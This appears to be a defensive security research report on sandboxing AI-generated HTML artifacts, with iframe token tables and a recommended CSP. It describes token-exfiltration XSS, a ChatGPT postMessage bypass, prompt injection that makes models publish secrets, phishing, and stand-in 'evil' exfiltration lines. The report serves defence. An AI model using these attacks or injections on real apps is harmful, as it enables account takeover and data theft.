# Security and sandboxing of model-written HTML/JS artifacts (state as of December 2026)

Scope: threat model and minimum-safe architecture for a SvelteKit app on Vercel (Supabase auth cookies on the main origin) that shows model-written interactive HTML to a signed-in user and lets that user share it by public link.

Reading notes for the report writer:
- "Cited Findings" are only things read in a source during this research session. Where a finding came from a search-result summary and the page itself was not opened, it is marked "(snippet, not opened)".
- Things known from general web-platform knowledge but not re-verified in this session are in "Inferences" and marked "(not re-verified)".
- Several 2026 CVE numbers were returned by search with inconsistent dates across mirrors. Treat CVE IDs as pointers and confirm on the linked GitHub advisory before quoting them.

---

## 1. How do the major products isolate artifacts?

### Takeaway
Every serious product converges on the same three layers: (1) the model's page runs on a different site than the app (a "usercontent" domain, often one subdomain per artifact), (2) inside a sandboxed iframe, (3) under a CSP that blocks network egress by default. The products that skipped layer 1 or added `allow-same-origin` to a same-origin frame (Open WebUI, repeatedly) are the ones with account-takeover CVEs.

### Cited Findings

**Claude artifacts (Anthropic)**
- Anthropic's own 2024 engineering account says artifacts run in a sandboxed iframe to protect the main session and use strict CSPs to limit network access (as summarized by Simon Willison). [Simon Willison, 28 Aug 2024](https://www.simonwillison.net/2024/Aug/28/how-anthropic-built-artifacts)
- Third-party inspection (Pluto Security, dated 6 Aug 2026): each web artifact is served from its own origin, `<uuid>.frame.claudeusercontent.com`, not from `claude.ai`, and two artifacts cannot see each other. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- CSP as quoted by Pluto: `default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' blob:;` plus `connect-src 'self'`, `form-action 'self'`, `object-src 'none'`, `webrtc 'block'`, `frame-ancestors 'self' https://claude.ai https://*.claude.ai`. Camera, microphone and geolocation are denied. Inline script, `eval` and `blob:` are allowed, so "artifacts run arbitrary JavaScript by design". [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Pluto tested outbound requests from a probe artifact over five channels (`fetch`, `XMLHttpRequest`, WebSocket, image beacon, `sendBeacon`). All were blocked in the browser and the collector logged nothing. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Connectors (the artifact reading the viewer's connected apps) are called by the parent page under the viewer's session. "The in-page bridge is a message-passing stub that holds no token." Artifacts that use connectors cannot be made public. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Published vs private: org-shared artifacts live at `claude.ai/code/artifact/<uuid>` and are served with `x-robots-tag: none`. Free-plan public artifacts at `claude.ai/public/artifacts/<uuid>` have no `x-robots-tag` and are not disallowed in robots.txt, so they can be indexed. The publish dialog warns the page will be "accessible to anyone on the internet and potentially visible in search engine results." [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Official help text: "Artifacts start private to you." Public artifacts show: "Some public artifacts, like apps and games, show a notice because they run code controlled by their creator, not Anthropic" and "This content is user-generated and unverified, and Anthropic is not responsible for it." Also: "You should report artifacts that are suspicious or may violate laws or our policies." "Before entering anything sensitive, check whether the artifact uses shared storage and who can edit it." [Anthropic help center](https://support.claude.com/en/articles/9487310-what-are-artifacts-and-how-do-i-use-them)
- Libraries: the "scripts only from `https://cdnjs.cloudflare.com`" rule appears in unofficial copies of the artifact system prompt and community guides, and Simon Willison noted in 2024 that artifacts "can load most code that is available via cdnjs". No official Anthropic page confirming the current list was found. [Simon Willison, 9 Jul 2024](https://www.simonwillison.net/2024/Jul/9/claude-share-artifacts); [community guide](https://github.com/Microtechx-GmbH/claude-artifacts-guide) (snippet, not opened). Conflict: the CSP Pluto captured in Aug 2026 (`script-src 'self' 'unsafe-inline' 'unsafe-eval' blob:`) lists no CDN host at all, which implies the newer artifact pages are self-contained. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)

**ChatGPT (HTML preview, formerly Canvas) and OpenAI Apps SDK**
- ChatGPT's HTML Preview "runs in a restricted frame on a different web address", so the browser treats it as a separate site and it cannot read the main ChatGPT page directly. [Parameter Labs, 28 Oct 2026](https://www.parameter.ai/labs/we-found-a-gap-at-openai)
- Apps SDK: "Widgets run inside an isolated iframe with a strict Content Security Policy." Widgets cannot use `window.alert`, `window.prompt`, `window.confirm`, or `navigator.clipboard`. Nested frames are off by default and are opened per origin through `_meta.ui.csp.frameDomains`. Network is governed by declared `connectDomains` and `resourceDomains`. [OpenAI Apps SDK security guide](https://developers.openai.com/apps-sdk/guides/security-privacy)
- Widget origins are derived from the app's domain or a hash of the MCP server URL, with examples under `web-sandbox.oaiusercontent.com`. [OpenAI widget origin migration guide](https://developers.openai.com/plugins/guides/widget-origin-migration) (snippet, not opened)
- OpenAI data guidance: "keep secrets and tokens out of component props", "Assume prompt injection and malicious inputs will reach your server", require human confirmation for irreversible operations. [OpenAI Apps SDK security guide](https://developers.openai.com/apps-sdk/guides/security-privacy)
- A developer who inspected ChatGPT Apps in dev tools saw "a sandbox proxy iframe wrapping an inner iframe, with a message bridge in the middle": outer static proxy on its own origin, inner frame holding the untrusted app. [dev.to, Jan 2026](https://dev.to/infoxicator/i-reverse-engineered-chatgpt-apps-iframe-sandbox-2ok3)

**MCP Apps (SEP-1865, spec version 2026-01-26)**
- "If the Host is a web page, it MUST wrap the View and communicate with it through an intermediate Sandbox proxy." "The Host and the Sandbox MUST have different origins." "The Sandbox MUST have the following permissions: `allow-scripts`, `allow-same-origin`." [MCP Apps spec 2026-01-26](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- Default CSP when the app declares nothing: `default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; media-src 'self' data:; connect-src 'none';`. "Host MAY further restrict but MUST NOT allow undeclared domains." Omitted frame domains means `frame-src 'none'`. Omitted base URI domains means `base-uri 'self'`. `object-src 'none'` is required. [MCP Apps spec 2026-01-26](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- Permissions (camera, microphone, geolocation, clipboardWrite) are opt-in: "Hosts MAY honor these by setting appropriate iframe `allow` attributes." [MCP Apps spec 2026-01-26](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- The spec's own threat list: "Malicious server delivers harmful HTML content", "Compromised View attempts to escape sandbox", "View attempts unauthorized tool execution", "View exfiltrates sensitive host data", "View performs phishing or social engineering". It concedes: "Social engineering: UI can still display misleading content. Hosts should clearly indicate sandboxed UI boundaries." and "Malicious View can consume CPU/memory. Hosts should implement resource limits." [MCP Apps spec 2026-01-26](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- Hosts differ in how much of the declared CSP they honor. Microsoft's Cowork guide says it applies only `frameDomains`. [Microsoft Learn](https://learn.microsoft.com/microsoft-365/copilot/cowork/mcp-apps-support) (snippet, not opened)

**Gemini Canvas**
- Google's only relevant statement found: "Use caution when interacting with shared content, like public Gemini Apps chats or Gemini Canvas web apps" from unknown providers. The page points to a separate "Canvas safety & security in Gemini Apps" article. [Google Gemini help](https://support.google.com/gemini/answer/16188217)

**Open WebUI**
- Artifacts and HTML previews render in an iframe. The setting "iframe Sandbox Allow Same Origin" exists and is supposed to be off by default, but several code paths hardcoded `allow-scripts` together with `allow-same-origin` on content served from the app's own origin, each one a stored XSS with account takeover:
  - GHSA-4vrc-m9ch-6m3r (CVE-2026-45303, High, CVSS 7.7, published 8 May 2026): HTML rendering view used `sandbox="allow-scripts allow-forms allow-same-origin"`. Proof of concept reads `localStorage.getItem('token')` and sends it out. Affected below 0.6.5. Delivery routes named: shared chat clone, uploaded file content, imported conversation. [GitHub advisory](https://github.com/open-webui/open-webui/security/advisories/GHSA-4vrc-m9ch-6m3r)
  - GHSA-vjm7-m4xh-7wrc (CVE-2026-26193, High): editing chat history to add an `embeds` property loaded content in an iframe with both tokens regardless of the user setting. Fixed in 0.6.44. [GitHub advisory](https://github.com/open-webui/open-webui/security/advisories/GHSA-vjm7-m4xh-7wrc) (snippet, not opened)
  - GHSA-xc8p-9rr6-97r2 (CVE-2026-26192, High): citation `html` metadata rendered in an iframe with both tokens hardcoded. Fixed in 0.7.0. [GitHub advisory](https://github.com/open-webui/open-webui/security/advisories/GHSA-xc8p-9rr6-97r2) (snippet, not opened)
  - GHSA-jmc6-2wr8-h3wj: terminal port-preview iframe always granted same-origin, 0.8.11 through 0.11.0, fixed 0.11.1. [OSV](https://osv.dev/vulnerability/GHSA-jmc6-2wr8-h3wj) (snippet, not opened)
  - GHSA-9wj4-mcm3-ppj6 (Moderate): tool-call embed markup in user messages rendered as scripted iframes, fixed 0.11.4. Impact limited by default because the embed sandbox lacks same-origin. [GitHub advisory](https://github.com/open-webui/open-webui/security/advisories/GHSA-9wj4-mcm3-ppj6) (snippet, not opened)
  - Fix pattern: remove unconditional `allow-same-origin` and gate it behind a setting that defaults to false. [Open WebUI PR 26907](https://github.com/open-webui/open-webui/pull/26907) (snippet, not opened)

**LibreChat**
- Artifact preview "runs in a sandboxed iframe that uses CodeSandbox's Sandpack". Supported types: React, HTML, SVG, Markdown, Mermaid. React artifacts can import only a fixed set of libraries, any other import fails. Admins can self-host the Sandpack bundler. [LibreChat docs](https://www.librechat.ai/docs/features/artifacts)
- CVE-2026-54025 (GHSA-3phr-62qf-cxf3): stored XSS via unescaped image alt text in the Markdown artifact preview, HTML assigned through `innerHTML` inside the Sandpack preview iframe. Fixed in 0.8.4-rc1. [OSV](https://osv.dev/vulnerability/CVE-2026-54025) (snippet, not opened)

**Other reference implementations**
- Datasette Apps (launched June 2026) and Simon Willison's own tools use `sandbox="allow-scripts"` plus a CSP `<meta>` injected as the first bytes of the frame content, without a separate domain. [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/); [Simon Willison, 3 Apr 2026](https://simonwillison.net/2026/Apr/3/test-csp-iframe-escape/)
- A production write-up (JetRockets, 11 Sep 2026) uses: separate registrable domain serving a static shim, app hands HTML to the shim by `postMessage`, shim writes it into a nested frame with `sandbox="allow-scripts"`, header CSP starting from `default-src 'none'`, Permissions-Policy denying everything. [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)

### Inferences
- The "double iframe" (outer shim on a usercontent domain with `allow-scripts allow-same-origin`, inner frame with `allow-scripts` only) exists so the outer frame has a real, stable origin the host can check in `postMessage` and can carry header-delivered CSP, while the model's code still gets an opaque origin. `allow-same-origin` on the outer frame is safe only because that frame's origin is not the app's origin.
- Claude's design moved from "cdnjs allowlist" (2024) to "no third-party script hosts, everything inline" (2026 capture). That matches the lesson of the ChatGPT October 2026 chain (an allowlisted script host became the bypass).

### Gaps
- Gemini Canvas: no primary or researcher source found for the preview origin, sandbox tokens, or CSP. (Unverified recollection: previews are served from a `usercontent.goog` sandbox host. Do not cite without checking.)
- Exact `sandbox` attribute tokens used by claude.ai and chatgpt.com on their artifact iframes were not found in any source read. Only the CSP and origin facts above are sourced.
- E2B: not researched in this session. E2B is a server-side code sandbox (cloud micro VMs for running model-written code), which is a different problem from rendering model-written HTML in the viewer's browser. It does not replace any browser-side control below. (Not re-verified, see https://e2b.dev/docs.)
- LibreChat's bundler host and any telemetry to CodeSandbox were not confirmed (the configuration page was not read).

---

## 2. What are the real attack classes?

### Takeaway
Two things are actually dangerous for this app: model-written script running with the app's origin (account takeover), and a public link on the app's domain being used to fool strangers. Everything else (beacons, miners, popups) is contained once the page has an opaque origin and no network egress. Prompt injection is the reason to assume every artifact is hostile even though "our own model wrote it".

### Cited Findings

| Attack class | Evidence it is real | Source |
|---|---|---|
| XSS against the host app when rendered same-origin, token theft | Open WebUI CVE-2026-45303: iframe with `allow-scripts allow-same-origin` on app-origin content, PoC reads the auth token from localStorage and exfiltrates it. DeepSeek chat (late 2024): prompt injection in an uploaded document made the chat render JavaScript, and "all that was needed to take-over a user's session was the userToken stored in localStorage". | [GHSA-4vrc-m9ch-6m3r](https://github.com/open-webui/open-webui/security/advisories/GHSA-4vrc-m9ch-6m3r); [Embrace The Red](https://embracethered.com/blog/posts/2024/deepseek-ai-prompt-injection-to-xss-and-account-takeover) (snippet, not opened) |
| Sandbox is fine but a bridge is not | ChatGPT, Oct 2026: a sandboxed preview frame sent a `postMessage` to a listener on the main page that accepted any origin and inserted HTML via `innerHTML`, which created an unsandboxed `srcdoc` iframe on `chatgpt.com`. Attacker could list and read private conversations. Delivered by a public share link, preview ran automatically. | [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai) |
| Prompt injection writes the artifact | Pluto planted instructions and found secrets embedded in a non-rendering `<script>` block were published in 10 of 85 injection attempts. "No content inspection between the model and the backend." In one session 28 publishes went out without a human prompt. | [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/) |
| Exfiltration by fetch, XHR, WebSocket, image beacon, sendBeacon | These are the first five channels a tester tries. Blocked on Claude by CSP. | [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/) |
| Exfiltration by WebRTC | `connect-src` does not cover WebRTC. One Sept 2026 test reports a STUN request reached the wire in Chromium, Chrome and WebKit despite `webrtc 'block'`. | [w3c/webappsec-csp issue 92](https://github.com/w3c/webappsec-csp/issues/92) (snippet, not opened); [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html) |
| Exfiltration by DNS prefetch and preconnect | W3C's Connection Allowlists draft names DNS prefetch and WebRTC as channels that never fit CSP's model. WebKit opened a bare TCP connection for a preconnect hint in the Sept 2026 test. | [W3C Connection Allowlists](https://w3c.github.io/connection-allowlists/) (snippet, not opened); [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html) |
| Exfiltration by navigation (data in the query string) | `navigate-to`, the CSP directive meant to stop this, was removed from the spec in Sept 2022 and never shipped in any browser. "A top-level document can also exfiltrate by navigating itself, which no CSP directive or sandbox token prevents." | [content-security-policy.com](https://content-security-policy.com/navigate-to/) (snippet, not opened); [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html) |
| Allowlisted script host becomes the bypass (supply chain) | ChatGPT Oct 2026: CSP allowed scripts from YouTube, a YouTube oEmbed JSONP endpoint reflected the callback name, so attacker JavaScript ran. Datasette Apps case: a low-privilege user allowlisted their own server and socially engineered an admin. "Any allow-listed origin is a data egress channel." | [Parameter Labs](https://www.parameter.ai/labs/we-found-a-gap-at-openai); [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/) |
| Phishing and brand abuse on a trusted domain | Claude artifact posing as a Claude Desktop download page, July 2026, 29+ organizations, SectopRAT. Lovable: tens of thousands of malicious URLs per month since Feb 2025. v0: fake Okta and Microsoft 365 sign-in pages, reported 1 Jul 2025. Details in section 9. | [Huntress](https://www.huntress.com/blog/ai-attack-surface); [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing); [Okta](https://www.okta.com/blog/threat-intelligence/okta-observes-v0-ai-tool-used-to-build-phishing-sites/) |
| "Paste this into Terminal" and "enter your secret here" pages | Shared `claude.ai/share`, ChatGPT and Grok conversations told users to paste commands (ClickFix), delivering MacSync and AMOS stealers (Dec 2025 through Aug 2026). No script needed at all. | [Huntress](https://www.huntress.com/blog/ai-attack-surface) |
| Resource abuse (miners, infinite loops) | MCP Apps spec: "Malicious View can consume CPU/memory. Hosts should implement resource limits." | [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx) |
| Stale access after unshare | Chromium's back/forward cache can restore a rendered artifact on Back without rerunning the authorization check. | [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html) |
| Popups, top navigation, modals, downloads | Each is a separate sandbox token that is off unless granted (see section 3). | [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe) |

### Inferences
- Storage access and tracking: with an opaque origin the page has no cookies or localStorage, so it cannot track a viewer across visits by itself. A tracking pixel needs an image request to an outside host, which `img-src data: blob:` blocks.
- Clickjacking has two directions. (a) Someone frames your share page on their site: stop it with `frame-ancestors` on the share page. (b) The artifact draws fake app chrome ("Session expired, sign in again") inside your real app: the browser cannot stop this, so the frame needs a visible border and label that the artifact cannot paint over.
- CSS-only leaks (`background: url(https://evil/?x=...)`, `@import`, `@font-face`) are ordinary subresource loads and are blocked by `img-src`, `style-src`, `font-src` under `default-src 'none'`. They matter mainly for the "sanitized HTML, no JS" alternative, where people forget CSS can make requests.
- What the artifact can leak is only what you put into it. If the artifact contains the user's project data and has zero egress, a prompt-injected artifact cannot send that data anywhere on its own. The remaining path is persuading the user to click or copy.

### Gaps
- No documented real-world incident of a crypto miner inside an AI artifact was found. Treat as theoretical but cheap for an attacker.
- No measured data on how often prompt injection succeeds at producing a malicious artifact in project-management style contexts, beyond Pluto's 10 of 85.

---

## 3. iframe sandbox tokens, the right set, srcdoc vs a separate domain

### Takeaway
Right set for running model-written JavaScript: `sandbox="allow-scripts"` and nothing else (add `allow-forms` only if in-page forms need native submit, which they almost never do). Never `allow-same-origin` on anything served from or created by the app's own origin. `sandbox` plus `srcdoc` is enough to keep the page out of the app's cookies and DOM, and it is what several shipping tools do, but a separate registrable domain is still the recommended design once public share links exist, because it survives mistakes that srcdoc does not.

### Cited Findings
Token meanings (all quotes from [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)):

| Token | What it turns on | Verdict for artifacts |
|---|---|---|
| (empty `sandbox=""`) | Nothing. No scripts, forms, popups, opaque origin. | Use for the no-JS (static HTML) option |
| `allow-scripts` | "Allows the page to run scripts (but not create pop-up windows)." | Required for interactive artifacts |
| `allow-same-origin` | Without it "the resource is treated as being from a special origin that always fails the same-origin policy (potentially preventing access to data storage/cookies and some JavaScript APIs)." | Never on app-origin or srcdoc content |
| `allow-forms` | "Allows the page to submit forms." Without it a form displays but submitting does nothing. | Leave off. JS can still read inputs |
| `allow-popups` | "Allows popups (created, for example, by `Window.open()` or `target="_blank"`)." Otherwise they "silently fail". | Leave off |
| `allow-popups-to-escape-sandbox` | New windows open without the sandbox flags. | Never |
| `allow-top-navigation` | "Lets the resource navigate the top-level browsing context." | Never |
| `allow-top-navigation-by-user-activation` | Same, only after a user gesture. | Never (one click on a fake button redirects the whole app tab) |
| `allow-top-navigation-to-custom-protocols` | Navigations to non-http protocols. "Also activated by `allow-popups` or `allow-top-navigation`." | Never |
| `allow-modals` | `alert()`, `confirm()`, `print()`, `prompt()`, and `beforeunload`. | Leave off (OpenAI also blocks these) |
| `allow-downloads` | Downloads via `<a download>` or navigation, "regardless of whether the user clicked on the link, or JS code initiated it". | Leave off. If "export CSV" is wanted, do it in the parent via a message |
| `allow-pointer-lock`, `allow-orientation-lock`, `allow-presentation` | Pointer Lock, screen orientation lock, presentation sessions. | Leave off |
| `allow-storage-access-by-user-activation` | Lets the frame request unpartitioned cookies. | Never |

- Why the pair defeats the sandbox: "When the embedded document has the same origin as the embedding page, it is strongly discouraged to use both `allow-scripts` and `allow-same-origin`, as that lets the embedded document remove the `sandbox` attribute, making it no more secure than not using the `sandbox` attribute at all." [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- The parent can still reach in: "When `allow-same-origin` is present, a same-origin parent document can still access and interact with the iframe's DOM even if `allow-scripts` is not set." [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- The warning that decides the share-link design: "Sandboxing is useless if the attacker can display content outside a sandboxed `iframe`, such as if the viewer opens the frame in a new tab. Such content should be also served from a separate origin to limit potential damage." [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- `srcdoc`: inline HTML, the document's location is `about:srcdoc`. [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- Why a separate registrable domain and not a subdomain: browser Site Isolation separates sites, not paths or subdomains. A subdomain shares the registrable domain, so "browsers may keep both in one renderer process". A second registrable domain "creates a site boundary browsers can enforce and keeps app cookies out of reach". GitHub uses github.io, not pages.github.com, for this reason. [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)
- Per-artifact subdomains only become separate sites if the domain is on the Public Suffix List. Google's guidance: create a sandbox domain, add it to the PSL so "foo.exampleusercontent.com and bar.exampleusercontent.com are cross-site", route `$RANDOM_VALUE.exampleusercontent.com/shim` to a static shim that receives the content by `postMessage`, turns it into a Blob and renders it in a sandboxed iframe. [web.dev, Securely hosting user data](https://web.dev/articles/securely-hosting-user-data)
- PSL friction: the list is volunteer-maintained, inclusion takes months and reaches users only through browser updates, so the JetRockets team ships one domain for all artifacts and relies on the opaque-origin sandbox. [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)
- The simpler option Google also accepts: serving the document with a `Content-Security-Policy: sandbox` response header. If process-level isolation (Spectre, renderer compromise) is out of scope, "using CSP sandbox is likely a sufficient solution". [web.dev](https://web.dev/articles/securely-hosting-user-data)
- Classic sandbox domains "purposefully do not share cookies with the main application domain", which is the point, but user content "isn't isolated from other user content" unless each gets its own subdomain or an opaque origin. [web.dev](https://web.dev/articles/securely-hosting-user-data)
- agentpatterns.ai position: prefer a separate origin with header CSP "for sensitive, auth-bearing parents". Same-domain srcdoc is "the fallback when separate hosting is impractical". [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/)

### Inferences
What an opaque origin (sandbox without `allow-same-origin`) can and cannot do:
- Cannot: read or write the app's cookies, localStorage, IndexedDB. Touch the parent DOM. Register a service worker. Be told apart from other opaque origins by a server (its `Origin` header is the literal `null`). (Not re-verified beyond the MDN quote above.)
- Can: run any JavaScript, use CPU and memory, draw anything, call `parent.postMessage`, navigate its own frame to any URL, and make any network request its CSP allows.
- Still same-process for srcdoc: a srcdoc frame is created by the app page, so it may share a renderer process with the app. That matters only for browser-bug or Spectre-class attacks, and for the practical point that an infinite loop in the artifact can freeze the app tab. A cross-site frame normally gets its own process. (Not re-verified.)

Is `sandbox="allow-scripts"` plus `srcdoc` alone enough? Honest answer:
- Enough for: a signed-in user viewing an artifact inside the app, provided (a) no `allow-same-origin` anywhere, (b) a CSP meta is the first thing in the srcdoc, (c) the raw HTML is never available at a URL on the app origin, (d) the parent has no sloppy `message` listener.
- Not enough by itself for public links, because the failure modes are all "one mistake away from full account takeover": a future endpoint that returns the raw HTML with `text/html` on the main origin, an "open in new tab" feature, a refactor that adds `allow-same-origin` to make something work (exactly the Open WebUI history), or a library that injects an unsandboxed frame (the ChatGPT history). On a separate domain, each of those mistakes costs nothing because there are no app cookies there.
- A separate registrable domain is therefore recommended, not strictly mandatory. It becomes mandatory the moment any URL returns artifact HTML as a document.
- Vercel shortcut: a second Vercel project on its default `something.vercel.app` hostname is already a different site from the app's domain, and `vercel.app` is believed to be on the Public Suffix List, so each project hostname is its own site. Downside: `vercel.app` hostnames are heavily abused and get blocked by corporate filters (see section 9), so a cheap dedicated domain (roughly the cost of one domain registration per year) is the better choice for share links. (PSL membership not re-verified, check https://publicsuffix.org/list/.)
- Supabase note: when the browser Supabase client is used, the session cookies are readable by JavaScript on the main origin, so any script execution on the main origin equals refresh-token theft. This raises the cost of a same-origin mistake. (Not re-verified, check the project's cookie flags.)

### Gaps
- No authoritative source read on whether current Chrome, Safari and Firefox put sandboxed srcdoc frames in a separate process by default in late 2026.

---

## 4. Content-Security-Policy for the artifact document

### Takeaway
Start from `default-src 'none'` and add back only inline script, inline style and `data:`/`blob:` media. No external hosts at all. Deliver by response header when the document is served from the sandbox domain, and by a `<meta>` as the first bytes when using srcdoc. A strict CSP stops requests but does not stop navigation, so the frame sandbox and the host page's own `frame-src` have to cover that.

### Cited Findings
- Reference policy used in production (JetRockets shim, header): `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'; frame-src 'self'; worker-src 'none'; webrtc 'block'`. The artifact's own `<meta>` restates the policy with `frame-src 'none'`. "Browsers intersect policies, so this can only tighten." [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)
- Minimal meta policy used by the srcdoc-only pattern: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:;`. [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/)
- MCP Apps default (for comparison): `default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; media-src 'self' data:; connect-src 'none';`. [MCP Apps spec](https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx)
- Claude (for comparison): `default-src 'self'`, `connect-src 'self'`, `form-action 'self'`, `object-src 'none'`, `webrtc 'block'`, `frame-ancestors 'self' https://claude.ai https://*.claude.ai`, where `'self'` is the per-artifact sandbox origin. [Pluto Security](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)
- Meta-tag CSP inside a `sandbox="allow-scripts"` frame holds: script in the frame "cannot escape or disable" it by removal, modification or document replacement, and it persisted even after the frame navigated to a `data:` URI. Tested on Chromium and Firefox. [Simon Willison, 3 Apr 2026](https://simonwillison.net/2026/Apr/3/test-csp-iframe-escape/)
- What a `<meta>` policy cannot carry: `frame-ancestors`, the CSP `sandbox` directive, and `report-uri`/`report-to`. The meta must be parsed before any guest script, so the app must control the first bytes. [agentpatterns.ai](https://www.agentpatterns.ai/security/browser-sandbox-agent-generated-html/) citing [content-security-policy.com](https://content-security-policy.com/examples/meta/)
- `navigate-to`: removed from the CSP spec (Sept 2022), never shipped. Chrome and Firefox only had it behind flags, Firefox deleted the code in version 132. "Remove it from your policy; it has no effect in any browser." The surviving related directive is `form-action`. [content-security-policy.com](https://content-security-policy.com/navigate-to/); [Mozilla bug 1918347](https://bugzilla.mozilla.org/show_bug.cgi?id=1918347) (snippets, not opened)
- `csp` attribute on `<iframe>`: MDN describes it as "A Content Security Policy enforced for the embedded resource" and points to `HTMLIFrameElement.csp`. [MDN iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
- What still leaks under a strict CSP: WebRTC (not covered by `connect-src`, `webrtc 'block'` reported as not enforced by any engine in a Sept 2026 test), preconnect in WebKit (bare TCP connection, no payload), DNS prefetch (unverified by that team), and the back/forward cache restoring a page after access was revoked. Those channels "cannot reach application data, cookies, storage, or DOM. They can carry the artifact's own contents, the viewer's IP, and the fact that they opened it." [HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)
- Conflict to flag: Claude ships `webrtc 'block'` in its CSP ([Pluto](https://pluto.security/learn/inside-claude-artifacts-how-your-agent-publishes-to-the-web/)) while the JetRockets test says no engine enforces it ([HackerNoon](https://hackernoon.com/three-security-boundaries-for-hosting-untrusted-ai-generated-html)). Include the directive (it is free) and do not rely on it.
- Firefox CVE-2025-6427 (2025): closed windows and removed iframes could bypass an inherited `connect-src`. It did not defeat the sandbox flag or the same-origin policy. [Mozilla bug 1966927](https://bugzilla.mozilla.org/show_bug.cgi?id=1966927) (snippet, not opened)
- The coming fix for the leak list: Chrome "Connection Allowlists", a `Connection-Allowlist` response header enforced by the browser before any connection, covering "navigations, redirects, and APIs including Fetch, WebRTC, WebTransport, DNS prefetch, preload, and WebSocket". Origin trial Chrome 148 to 151 (announced 16 Apr 2026), Chrome only, document contexts only. Generated code in "Sheets Canvas or development sandboxes" is a named use case. [Chrome for Developers](https://developer.chrome.com/blog/connection-allowlists-origin-trial)

### Inferences
Recommended policy for the artifact document (header on the sandbox domain, and repeated as the first `<meta>` in the artifact):

```
default-src 'none';
script-src 'unsafe-inline';
style-src 'unsafe-inline';
img-src data: blob:;
font-src data:;
media-src data: blob:;
connect-src 'none';
form-action 'none';
base-uri 'none';
object-src 'none';
frame-src 'none';
worker-src 'none';
webrtc 'block';
frame-ancestors https://<the app's origin>;      (header only)
sandbox allow-scripts;                            (header only)
```

- `'unsafe-inline'` for scripts is acceptable here and only here: the whole document is untrusted anyway and has nothing to protect. The dangerous part of an XSS is the origin it runs in, and this origin holds nothing.
- Leave out `'unsafe-eval'` unless a bundled library needs it (Claude allows it).
- The `sandbox allow-scripts` header directive means that even if someone opens the artifact URL directly in a tab, it still runs with an opaque origin and no popups. This is the cheap answer to MDN's "opens the frame in a new tab" warning.
- Navigation is the main leak CSP does not cover. Layered answer: (1) no `allow-top-navigation*` and no `allow-popups`, so the artifact can only navigate its own frame. (2) The host page that embeds the frame sets its own CSP `frame-src` to only the sandbox domain, which makes the browser refuse to load any other URL into that frame, including when the artifact tries `location = 'https://evil/?data'`. (Believed correct for Chromium, Firefox and Safari, not re-verified, confirm with a three-line test page.) (3) Add `Connection-Allowlist` when it ships outside the origin trial.
- srcdoc gotcha for SvelteKit: an `about:srcdoc` frame inherits the embedding page's CSP in addition to its own meta. If the app later turns on a nonce-based `script-src` in `svelte.config.js`, inline scripts inside srcdoc artifacts will stop running. Serving the artifact from the sandbox domain avoids this. (Not re-verified.)
- On the app side, never answer CORS with `Access-Control-Allow-Origin: null`, and keep auth cookies `SameSite=Lax` or stricter. A sandboxed frame's requests arrive with `Origin: null`, and allowing that origin with credentials is a known account-data leak. (Not re-verified, see PortSwigger's CORS notes at https://portswigger.net/web-security/cors.)

### Gaps
